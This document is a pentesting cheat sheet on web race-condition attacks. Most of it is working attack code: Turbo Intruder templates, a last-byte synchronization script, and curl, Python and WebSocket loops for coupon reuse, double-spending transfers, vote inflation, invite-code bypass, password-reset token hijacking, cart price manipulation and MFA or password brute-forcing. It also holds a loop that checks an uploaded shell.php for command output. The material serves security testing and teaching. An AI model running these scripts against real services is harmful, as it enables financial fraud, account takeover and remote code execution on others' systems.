# Race Conditions

## Summary

Race conditions occur when the outcome of a process depends on the timing or sequence of uncontrollable events (concurrent requests). In web applications, attackers exploit the window between a security check (time-of-check) and the action it guards (time-of-use) — a TOCTOU vulnerability — to bypass limits, duplicate actions, or corrupt state.

Modern techniques like HTTP/2 single-packet attacks and last-byte synchronization allow sending dozens of requests that arrive within microseconds of each other, making race windows reliably exploitable even when they're narrow.

## Tools

| Tool | Description |
|------|-------------|
| [Turbo Intruder](https://github.com/PortSwigger/turbo-intruder) | Burp extension for high-speed concurrent requests |
| Burp Suite Repeater (group send) | Send parallel request group in HTTP/2 single-packet |
| [race-the-web](https://github.com/TheHackerDev/race-the-web) | Go-based race condition testing tool |
| [racepwn](https://github.com/racepwn/racepwn) | Race condition exploitation framework |
| [h2spacer](https://github.com/nxenon/h2spacer) | HTTP/2 single-packet attack helper |
| curl + bash loops | Simple parallel request sending |
| Python asyncio/aiohttp | Custom concurrent request scripts |

---

## Synchronization Techniques

### HTTP/2 Single-Packet Attack

HTTP/2 multiplexes multiple requests over a single TCP connection. By withholding the final DATA frame of multiple requests and releasing them together, all requests arrive in a single TCP packet — eliminating network jitter.

```python
# Turbo Intruder script for single-packet attack
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.HTTP2)

    # Queue 20 requests
    for i in range(20):
        engine.queue(target.req, gate='race1')

    # Release all at once
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

### Last-Byte Synchronization (HTTP/1.1)

For HTTP/1.1, send all requests except the final byte, then complete them simultaneously:

```python
import socket
import ssl
import threading

def send_request(host, port, request_data, barrier):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((host, port))
    ssock = ctx.wrap_socket(sock, server_hostname=host)

    # Send all but last byte
    ssock.send(request_data[:-1])

    # Wait for all threads to reach this point
    barrier.wait()

    # Send last byte simultaneously
    ssock.send(request_data[-1:])

    response = ssock.recv(4096)
    print(response.decode())
    ssock.close()

host = 'target.com'
port = 443
num_requests = 20
barrier = threading.Barrier(num_requests)

request = (
    b"POST /api/apply-coupon HTTP/1.1\r\n"
    b"Host: target.com\r\n"
    b"Cookie: session=abc123\r\n"
    b"Content-Type: application/x-www-form-urlencoded\r\n"
    b"Content-Length: 11\r\n\r\n"
    b"coupon=SALE"
)

threads = []
for i in range(num_requests):
    t = threading.Thread(target=send_request, args=(host, port, request, barrier))
    threads.append(t)
    t.start()

for t in threads:
    t.join()
```

### Connection Warming

Establish connections beforehand to reduce first-request latency variance:

```python
# Turbo Intruder with connection warming
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.HTTP2)

    # Warm the connection with an innocuous request
    engine.queue(target.req, gate='warmup')
    engine.openGate('warmup')

    # Now queue the race attack
    for i in range(20):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')
```

---

## Limit Overrun Race Conditions

The most common type. The application checks a limit, performs an action, then updates the limit — but concurrent requests can pass the check before any update occurs.

### Coupon / Discount Code Reuse

```
Intended flow:
1. Check if coupon is already applied → No
2. Apply discount
3. Mark coupon as used

Race window between steps 1 and 3.
```

**Turbo Intruder:**
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.HTTP2)

    request = '''POST /api/apply-coupon HTTP/2
Host: target.com
Cookie: session=%s
Content-Type: application/x-www-form-urlencoded

coupon=DISCOUNT20''' % target.cookies

    for i in range(20):
        engine.queue(request, gate='race1')
    engine.openGate('race1')
```

### Double Spending / Balance Transfer

```
Intended flow:
1. Check balance >= transfer amount → Yes ($100 >= $100)
2. Deduct from sender
3. Credit to receiver

Race: 10 simultaneous transfers of $100 from a $100 balance.
```

```bash
# Quick bash test
for i in $(seq 1 20); do
    curl -s -X POST https://target.com/api/transfer \
        -H "Cookie: session=abc123" \
        -d "amount=100&to=attacker" &
done
wait
```

### Vote / Like Manipulation

```python
import aiohttp
import asyncio

async def send_vote(session, url):
    async with session.post(url, data={'post_id': '1337'}) as resp:
        return resp.status

async def main():
    async with aiohttp.ClientSession(cookies={'session': 'abc123'}) as session:
        tasks = [send_vote(session, 'https://target.com/api/vote') for _ in range(50)]
        results = await asyncio.gather(*tasks)
        print(f"Success: {results.count(200)}, Failed: {results.count(429)}")

asyncio.run(main())
```

### Account Registration Bypass

Race to register multiple accounts with the same invite code or email:

```python
# Turbo Intruder
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.HTTP2)

    for i in range(10):
        req = '''POST /api/register HTTP/2
Host: target.com
Content-Type: application/json

{"email":"attacker+%d@evil.com","invite":"SINGLE_USE_CODE"}''' % i
        engine.queue(req, gate='race1')
    engine.openGate('race1')
```

---

## Single-Endpoint Race Conditions

### Password Reset Token Race

Request multiple password resets simultaneously — the application may generate and send the same token to multiple emails if the token generation is not atomic:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.HTTP2)

    # Victim's reset
    req1 = '''POST /forgot-password HTTP/2
Host: target.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.com'''

    # Attacker's reset
    req2 = '''POST /forgot-password HTTP/2
Host: target.com
Content-Type: application/x-www-form-urlencoded

email=attacker@evil.com'''

    engine.queue(req1, gate='race1')
    engine.queue(req2, gate='race1')
    engine.openGate('race1')
```

If both requests hit the same token-generation logic simultaneously, the attacker may receive a valid token for the victim's account.

### Email Verification Race

```
1. User requests email change to attacker@evil.com
2. Simultaneously request email change to victim@target.com
3. Verification email for victim@target.com may be sent to attacker@evil.com
   (or the token generated for step 1 works for step 2)
```

---

## Multi-Endpoint Race Conditions

### Add to Cart + Checkout Race

```
Thread A: POST /api/checkout (with $5 item in cart)
Thread B: POST /api/cart/add (adds $500 item)

If Thread A's price calculation completes before Thread B's cart modification is committed,
the $500 item may be charged at $5.
```

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.HTTP2)

    checkout_req = '''POST /api/checkout HTTP/2
Host: target.com
Cookie: session=abc123
Content-Type: application/json

{"payment_method":"card_xxxx"}'''

    add_item_req = '''POST /api/cart/add HTTP/2
Host: target.com
Cookie: session=abc123
Content-Type: application/json

{"item_id":"expensive_item","qty":1}'''

    engine.queue(checkout_req, gate='race1')
    engine.queue(add_item_req, gate='race1')
    engine.openGate('race1')
```

### Authentication + Profile Update Race

```
Thread A: POST /api/login (logs in as low-priv user)
Thread B: POST /api/update-profile (changes role/permissions)

The session created by Thread A may inherit permissions set by Thread B
if the session initialization reads profile data mid-update.
```

---

## Partial Construction Race Conditions

Objects may be temporarily in an insecure state during multi-step creation.

### User Registration Partial State

```
Step 1: Create user record (default role: admin)
Step 2: Set role to 'user'
Step 3: Set password hash

Race: Access the account between Step 1 and Step 2 when it still has admin role.
```

### File Upload Processing Race

```
Step 1: File uploaded to temp directory
Step 2: Antivirus scan
Step 3: Move to final location OR delete

Race: Access the malicious file at its temp path between Step 1 and Step 2.
```

```bash
# Continuously request the uploaded file during processing
while true; do
    curl -s "https://target.com/uploads/temp/shell.php" | grep -q "uid=" && echo "SHELL EXECUTED" && break
done &

# Upload malicious file
curl -X POST https://target.com/api/upload \
    -F "file=@shell.php" \
    -H "Cookie: session=abc123"
```

---

## Session-Based Race Conditions

### Session Overwrite

```
Thread A: POST /login (as user1) → Sets session.user = user1
Thread B: POST /login (as user2) → Sets session.user = user2

If both use the same session ID (cookie), the last write wins,
but other session attributes may be from the first login.
```

### OAuth Token Race

```
Thread A: GET /callback?code=CODE_A (legitimate)
Thread B: GET /callback?code=CODE_B (attacker's)

If the app stores the OAuth token in the session and both callbacks
hit the same session, the attacker's token may overwrite the legitimate one.
```

---

## Database-Level Race Conditions

### SELECT-then-INSERT Race

```sql
-- Thread A
SELECT COUNT(*) FROM votes WHERE user_id = 1 AND post_id = 1; -- Returns 0
INSERT INTO votes (user_id, post_id) VALUES (1, 1); -- Succeeds

-- Thread B (simultaneous)
SELECT COUNT(*) FROM votes WHERE user_id = 1 AND post_id = 1; -- Also returns 0 (Thread A hasn't committed)
INSERT INTO votes (user_id, post_id) VALUES (1, 1); -- Also succeeds → double vote
```

### READ-UPDATE Race (Balance)

```sql
-- Thread A
SELECT balance FROM accounts WHERE id = 1; -- Returns 100
UPDATE accounts SET balance = balance - 100 WHERE id = 1; -- Sets to 0

-- Thread B (simultaneous)
SELECT balance FROM accounts WHERE id = 1; -- Also returns 100 (Thread A not committed)
UPDATE accounts SET balance = balance - 100 WHERE id = 1; -- Sets to 0 again → $200 spent from $100
```

---

## Burp Suite Race Condition Testing

### Repeater Group Send (HTTP/2)

1. Create multiple tabs in Repeater with the target request
2. Select all tabs → right-click → "Add to group"
3. Set connection to HTTP/2
4. Click "Send group (parallel)"

All requests are sent in a single HTTP/2 packet.

### Turbo Intruder Templates

**Rate limit bypass:**
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.HTTP2)

    passwords = ['password', '123456', 'admin', 'letmein', 'welcome']

    for pwd in passwords:
        req = target.req.replace('§password§', pwd)
        engine.queue(req, gate='race1')

    engine.openGate('race1')

def handleResponse(req, interesting):
    if '302' in req.response or 'dashboard' in req.response:
        table.add(req)
```

---

## Detection Methodology

### Step 1: Identify Rate-Limited or State-Dependent Endpoints

- Coupon/promo code application
- Money transfers / balance operations
- Voting / rating systems
- File upload + processing
- Registration with invite codes
- Password reset flows
- Multi-step transactions (cart → checkout)

### Step 2: Determine Synchronization Method

| Server Support | Technique |
|---------------|-----------|
| HTTP/2 | Single-packet attack (best) |
| HTTP/1.1 only | Last-byte synchronization |
| Load balanced | Multiple connections, connection warming |

### Step 3: Establish Baseline

Send requests sequentially and record normal behavior:
- Expected response codes
- Expected state changes
- Error messages for duplicate actions

### Step 4: Send Concurrent Requests

Use the appropriate synchronization technique to send 10-30 identical requests simultaneously.

### Step 5: Analyze Results

- Count successful operations vs. expected (1 success = no race; >1 = race condition)
- Check for state inconsistencies
- Look for different response codes/bodies among parallel responses
- Verify final state (balance, vote count, applied coupons)

### Step 6: Increase Window

If initial tests fail:
- Add more concurrent requests (20 → 50 → 100)
- Try connection warming
- Test at different times (server load may affect timing)
- Chain with other operations that slow the critical section

---

## Advanced Techniques

### Time-Sensitive Operations

Some operations have windows tied to real-time:

```
MFA code valid for 30 seconds:
- Brute-force 1000 codes in parallel within the 30-second window
- Race against rate limiting that only kicks in after the first few requests
```

### Chained Race Conditions

Combine a race with another vulnerability:

```
1. Race to create two sessions with the same CSRF token
2. Use one session to generate a valid CSRF token
3. Use the token with the other session to perform CSRF
```

### Websocket Race Conditions

Websocket messages processed by worker threads can race:

```javascript
const ws = new WebSocket('wss://target.com/ws');
ws.onopen = () => {
    // Send multiple messages instantly
    for (let i = 0; i < 20; i++) {
        ws.send(JSON.stringify({action: 'transfer', amount: 100, to: 'attacker'}));
    }
};
```

---

## References

- [PortSwigger - Race Conditions](https://portswigger.net/web-security/race-conditions)
- [PortSwigger - Smashing the State Machine](https://portswigger.net/research/smashing-the-state-machine)
- [James Kettle - Race Conditions on the Web](https://portswigger.net/research/race-conditions-on-the-web)
- [HackTricks - Race Condition](https://book.hacktricks.xyz/pentesting-web/race-condition)
- [PayloadsAllTheThings - Race Condition](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Race%20Condition)
- [OWASP - Testing for Race Conditions](https://owasp.org/www-community/attacks/Testing_for_Race_Conditions)
